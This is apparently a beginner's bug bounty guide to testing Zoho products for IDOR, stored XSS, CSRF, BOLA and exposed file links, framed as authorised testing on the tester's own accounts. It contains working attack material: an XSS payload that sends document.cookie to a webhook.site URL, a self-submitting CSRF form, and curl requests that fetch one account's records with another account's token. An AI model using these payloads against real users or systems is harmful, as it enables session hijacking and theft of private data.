# 5 Beginner-Friendly In-Scope Vulnerability Types for Zoho's Bug Bounty

All five types below are explicitly **in scope** for Zoho's programme and are
**not** on the exclusions list. They can be discovered manually with the tools in
[tools.md](tools.md).

> **Prerequisite**: Complete the tool setup in [tools.md](tools.md) before
> following any of the testing steps here. Always use **your own Zoho account**.
> Never attempt to access other users' data.

---

## 1. Insecure Direct Object Reference (IDOR)

### What it is
IDOR occurs when the application exposes internal database IDs (numbers or UUIDs)
in URLs or request parameters and does **not** verify that the logged-in user is
allowed to access the resource those IDs point to. An attacker can change the ID
value and read or modify another user's data.

**Example**: `GET /crm/leads/123456` — if you change `123456` to `123457` and see
someone else's lead, that is IDOR.

### Which Zoho product/feature to test
Zoho CRM, Zoho Projects, Zoho Desk — any feature that stores records (contacts,
tickets, tasks, files) identified by a numeric or UUID in the URL.

### Step-by-step manual testing

1. **Set up two test accounts** (Account A and Account B) on the same Zoho product.
   You must own both accounts.
2. Log in as **Account A** and create a resource (a contact, ticket, or document).
3. Open Burp Suite (proxy enabled). In Burp, go to **Proxy** → **HTTP history**.
4. Navigate to that resource in the browser. Find the request in Burp history that
   fetches the resource — note the object ID in the URL or body, e.g.
   `contactId=100001`.
5. Right-click the request → **Send to Repeater** (Ctrl+R).
6. Log out of Account A. Log in as **Account B**.
7. Copy Account B's session cookie from Burp history (look at any request after
   login for `Cookie: ZohoIAMSession=...`).
8. In Burp **Repeater**, replace Account A's session cookie with Account B's
   session cookie and keep Account A's `contactId=100001` unchanged. Click **Send**.
9. **Vulnerable** (IDOR confirmed): The response returns Account A's contact data
   while authenticated as Account B.
10. **Not vulnerable**: You receive a `403 Forbidden`, `401 Unauthorized`, or an
    empty/error response.

### Exact Burp settings needed

- **Proxy** → **HTTP history** — set the filter to show only the target Zoho host.
- **Repeater** — use the **Pretty** tab for JSON responses and **Raw** tab for form
  responses. Add a custom header if needed: `X-Forwarded-For` removed, keep only
  original cookies.

### Evidence to collect

| Item | How to capture |
|---|---|
| Request with Account A's ID but Account B's session | Burp Repeater → right-click → **Copy as curl command** |
| Response showing Account A's data | Burp Repeater → **Response** pane → copy raw text |
| Screenshot of Account A's data visible while logged in as B | Full-page screenshot of the Repeater response or browser tab |
| URLs for both accounts' resources | Copy from browser address bar |

### Valid Proof-of-Concept (PoC)

A valid PoC includes:
1. The **exact HTTP request** (method, URL, headers, body) with Account B's session
   cookie pointing to Account A's resource ID.
2. The **HTTP response** that shows Account A's private data.
3. A note confirming that when the same request is made with Account A's own session,
   the same data is returned — proving it is not just public data.

---

## 2. Stored Cross-Site Scripting (Stored XSS)

### What it is
Stored XSS (also called Persistent XSS) happens when user-supplied input is saved
to a database and later rendered as HTML in another user's browser **without proper
escaping**. An attacker injects a `<script>` tag (or equivalent) into a text field;
when an administrator or victim views that page, the script runs in their browser.

**Note**: The exclusions list removes *Self-XSS* (only you can trigger it) and XSS
on sandbox/user-content domains. You are looking for XSS that another user, such
as an admin, can trigger.

### Which Zoho product/feature to test
Zoho Desk (ticket comments/descriptions), Zoho Projects (task descriptions or
comments), Zoho CRM (notes or custom fields), or any feature where one user enters
text that another user (e.g., a support agent) will view.

### Step-by-step manual testing

1. Enable Burp proxy and log in to your test Zoho account.
2. Find a text input that will be **viewed by another user or in an admin panel**
   (ticket description, comment, note, task description).
3. Before submitting, enable **Intercept is on** in Burp Proxy.
4. Type a test payload into the field: `<img src=x onerror=alert(1)>` and submit.
5. Burp will intercept the request. Inspect the body — verify your payload is
   there — then click **Forward** to send it.
6. Navigate to the page that displays the saved content.
7. **Vulnerable**: A JavaScript alert box (`1`) appears, or your browser DevTools
   Console shows the script executed.
8. If the alert fires, replace the benign payload with a data-exfiltration PoC:

   ```
   <img src=x onerror="fetch('https://webhook.site/YOUR_UNIQUE_ID?c='+document.cookie)">
   ```

   Use a free [webhook.site](https://webhook.site) URL — check if your session
   cookie arrives at that URL. If it does, the XSS is exploitable for session
   hijacking and is a **High/Critical** finding.

9. **Not vulnerable**: The payload is displayed as plain text (e.g., shown as
   `&lt;img&gt;`) or is stripped.

### Exact Burp settings needed

- **Proxy** → **Intercept is on** while submitting the payload.
- **Proxy** → **HTTP history**: search for the intercepted POST request by filtering
  the host to the Zoho domain. Right-click → **Send to Repeater** to retry.
- In Repeater, URL-encode the payload if the field is in a URL parameter:
  `%3Cimg+src%3Dx+onerror%3Dalert(1)%3E`.

### Evidence to collect

| Item | How to capture |
|---|---|
| POST request containing the injected payload | Burp Repeater screenshot or copy-as-curl |
| Response showing the payload was saved (201/200 OK) | Burp response pane |
| Page that renders the stored payload | Browser URL in address bar |
| Alert box firing (or cookie exfiltration to webhook.site) | Full-page screenshot showing the alert, or webhook.site log |

### Valid Proof-of-Concept (PoC)

1. Request that stores the payload (POST with body).
2. Request that retrieves the page rendering the payload (GET).
3. Screenshot or screen recording showing the alert or the JavaScript execution.
4. If cookie exfiltration is possible, include the webhook.site log entry showing
   the received session cookie (redact the actual cookie value — just show the key
   name to prove exfiltration without exposing credentials).

---

## 3. Cross-Site Request Forgery (CSRF) on Authenticated State-Changing Actions

### What it is
CSRF tricks a logged-in user into unknowingly submitting a state-changing request
(for example, changing their email address, adding an API key, or modifying account
settings) by embedding a hidden form on an attacker-controlled page. The exclusions
list removes *logout CSRF* and *unauthenticated CSRF* — you are looking for CSRF
on sensitive **authenticated** state-changing actions.

### Which Zoho product/feature to test
- Zoho Accounts: changing the recovery email address or phone number
- Zoho CRM: creating a new API key or webhook
- Zoho Desk: modifying notification settings
- Any POST/PUT/DELETE request that changes account settings and uses only cookies
  for authentication (no CSRF token or a predictable one)

### Step-by-step manual testing

1. Enable Burp proxy. Log in to your Zoho account.
2. Perform the sensitive action (e.g., change your display name or notification
   email) while Burp is recording.
3. In Burp **HTTP history**, find the POST request for that action. Right-click →
   **Send to Repeater**.
4. Check the request for CSRF protection. Look for:
   - A hidden form field like `csrf_token`, `__RequestVerificationToken`,
     `_token`, or `nonce` in the request body.
   - A custom header like `X-CSRF-Token`, `X-Requested-With`, or `Origin`
     validation.
5. If there is **no CSRF token**, move to step 6. If there is a token, try:
   - Removing the token parameter entirely.
   - Setting it to an empty string.
   - Setting it to a random value.
   If the server **accepts the request** with a missing/invalid token, CSRF is
   confirmed.
6. Build a minimal proof-of-concept HTML file:

   ```html
   <!-- save as /tmp/csrf_poc.html and open in your browser while logged in -->
   <html>
   <body onload="document.forms[0].submit()">
     <form action="https://accounts.zoho.com/YOUR_ACTION_ENDPOINT" method="POST">
       <input type="hidden" name="param1" value="attacker_value" />
     </form>
   </body>
   </html>
   ```

   Replace `YOUR_ACTION_ENDPOINT`, `param1`, and `attacker_value` with the real
   values from Burp. Open the file in your browser while logged in to Zoho. If the
   action executes without any confirmation, CSRF is confirmed.

### Exact Burp settings needed

- **Repeater**: remove the CSRF token field from the body and click Send. Compare
  the response with a valid request.
- **Comparer**: use Burp **Comparer** (top menu) to diff a valid response against
  the response with a missing/forged token.

### Evidence to collect

| Item | How to capture |
|---|---|
| Original POST request with all headers and body | Burp Repeater screenshot |
| Modified POST request with CSRF token removed/invalid | Burp Repeater screenshot |
| Server response confirming action was executed (HTTP 200 with success message) | Burp response pane |
| PoC HTML file content | Include inline in the report |
| Browser screenshot showing the PoC triggered the action | Full-page screenshot |

### Valid Proof-of-Concept (PoC)

1. The PoC HTML file (or Burp Repeater request) that triggers the sensitive action
   without a valid CSRF token.
2. Before/after screenshots or Burp responses showing the account state changed.
3. A note describing the impact: "Any website visited by the logged-in user can
   perform this action on their behalf without consent."

---

## 4. Broken Object Level Authorization (BOLA) via API Endpoints

### What it is
BOLA is essentially the API-specific variant of IDOR (they overlap in concept).
Zoho's products expose REST APIs. If the API returns another user's data when you
substitute their object ID — and the access-control check is missing — that is BOLA.
BOLA is ranked as the #1 API security risk by OWASP API Security Top 10.

### Which Zoho product/feature to test
Zoho CRM REST API (`https://www.zohoapis.com/crm/v3/`), Zoho Desk REST API, or any
Zoho product that exposes a REST API you can call with your OAuth access token.

### Step-by-step manual testing

1. Sign up for the Zoho Developer console at `https://api-console.zoho.com/` with
   Account A. Create a client and obtain an **OAuth access token** with the minimum
   required scope (e.g., `ZohoCRM.modules.leads.READ`).
2. Use the API to list your own records and note an object ID:

   ```bash
   curl -H "Authorization: Zoho-oauthtoken YOUR_ACCESS_TOKEN" \
        "https://www.zohoapis.com/crm/v3/Leads"
   ```

   Copy one record's `id` field from the response.
3. Repeat steps 1–2 with **Account B** (your second test account) to get Account B's
   access token and one of Account B's record IDs.
4. Now use **Account A's token** to request **Account B's record ID**:

   ```bash
   curl -H "Authorization: Zoho-oauthtoken ACCOUNT_A_TOKEN" \
        "https://www.zohoapis.com/crm/v3/Leads/ACCOUNT_B_RECORD_ID"
   ```

5. **Vulnerable** (BOLA confirmed): The API returns Account B's record data to
   Account A.
6. **Not vulnerable**: The API returns `{"code":"PERMISSION_DENIED"}` or `403`.

### Exact tool settings needed

- Use `curl -v` to include verbose headers in your output.
- Save responses to files: `curl ... -o a_response.json` and `curl ... -o b_response.json`.
- Use `jq` for pretty-printing JSON responses:

  ```bash
  sudo apt install -y jq
  curl ... | jq .
  ```

### Evidence to collect

| Item | How to capture |
|---|---|
| curl command using Account A's token + Account B's object ID | Copy from terminal |
| Full response including HTTP status and JSON body | `curl -v ... 2>&1 \| tee response.txt` |
| Account B's own API response for that same record ID | Separate curl with Account B's token |
| Both are identical → confirms cross-account data access | Side-by-side diff: `diff a_response.json b_response.json` |

### Valid Proof-of-Concept (PoC)

1. Two `curl` commands — one per account — demonstrating access to the same record.
2. The responses showing that Account A can read Account B's private data.
3. A note explaining which scope was used and confirming the accounts are in separate
   organisations (different free trial accounts).

---

## 5. Sensitive Data Exposure via Insecure Direct File/Attachment Access

### What it is
Many web applications store user-uploaded files (attachments, exports, profile
pictures) at predictable, unauthenticated, or weakly-authenticated URLs. If a
direct URL to a file can be accessed without authentication (or with another user's
session), that is an information-disclosure / sensitive-data-exposure vulnerability.

### Which Zoho product/feature to test
Zoho WorkDrive, Zoho Desk (ticket attachments), Zoho CRM (email attachments or
imported CSVs), Zoho Mail (attachments stored as direct-download links).

### Step-by-step manual testing

1. Enable Burp proxy. Log in as Account A.
2. Upload a file (e.g., a text file containing the phrase `CONFIDENTIAL_A`).
3. In Burp **HTTP history**, find the request that retrieves or previews the file.
   Copy the full URL including any token parameter (e.g.,
   `https://workdrive.zoho.com/file/FILEID?authtoken=XXXXX`).
4. Open a private/incognito browser window (to simulate an unauthenticated user).
   Paste the URL and see if the file loads.
5. **Scenario 1 — No authentication check**: The file loads without any login.
   This is a direct, unauthenticated file exposure. Severity: **High/Critical**.
6. **Scenario 2 — Session-only check, no ownership check**: Log in as Account B.
   Paste Account A's file URL in Account B's browser. If the file loads, this is a
   cross-account IDOR on files. Severity: **High**.
7. **Scenario 3 — Predictable token or incrementing ID**: Check whether the
   file URL contains an incrementing integer. Try changing the integer by ±1 to
   see if you access another user's file.

### Exact Burp settings needed

- In **HTTP history**, right-click on the file-fetch request → **Copy URL**.
- In Repeater, test the URL with:
  - No cookie header (simulates unauthenticated access).
  - Account B's session cookie.
  - An empty or modified `authtoken` parameter.

### Evidence to collect

| Item | How to capture |
|---|---|
| Original file URL from Burp history | Copy URL from HTTP history |
| Unauthenticated access — response with file contents | Burp Repeater screenshot with no Cookie header |
| Cross-account access — response with Account A's file using B's session | Burp Repeater screenshot with B's cookie |
| File content confirming it is Account A's private data | Paste the first 2–3 lines of the file in the report |

### Valid Proof-of-Concept (PoC)

1. The file URL.
2. A Burp Repeater (or `curl`) request with no authentication / Account B's session.
3. The response body or a screenshot showing the file contents.
4. A statement confirming that removing the URL's auth token (if any) also allows
   access, confirming the file is not properly protected.

---

## Vulnerability Summary

| # | Vulnerability | OWASP Category | Typical Severity |
|---|---|---|---|
| 1 | IDOR | A01: Broken Access Control | Medium–High |
| 2 | Stored XSS | A03: Injection | Medium–High |
| 3 | CSRF on state-changing actions | A01: Broken Access Control | Medium |
| 4 | BOLA via REST API | A01: Broken Access Control | High |
| 5 | Sensitive Data Exposure via insecure file access | A02: Cryptographic Failures / A01: BAC | High |

---

*Always stop testing immediately if you access data that is not yours, and notify
Zoho of any Unauthorized Information you inadvertently encountered, as required by
the programme terms.*
